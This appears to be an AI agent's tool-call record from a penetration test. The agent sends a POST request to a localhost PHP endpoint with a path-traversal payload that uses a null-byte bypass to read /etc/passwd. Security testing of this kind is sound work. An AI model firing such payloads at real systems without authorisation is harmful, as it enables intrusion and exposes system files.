# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, success when HTTP 200 returned; check response for file content indicators or directory listings","directly_call_identifier":"test_sku_system_path_traversal_nullbyte","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","https":"auto","method":"POST","post-params":"id=..%2Fetc%2Fpasswd%00.jpg","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_system.php"}}
```

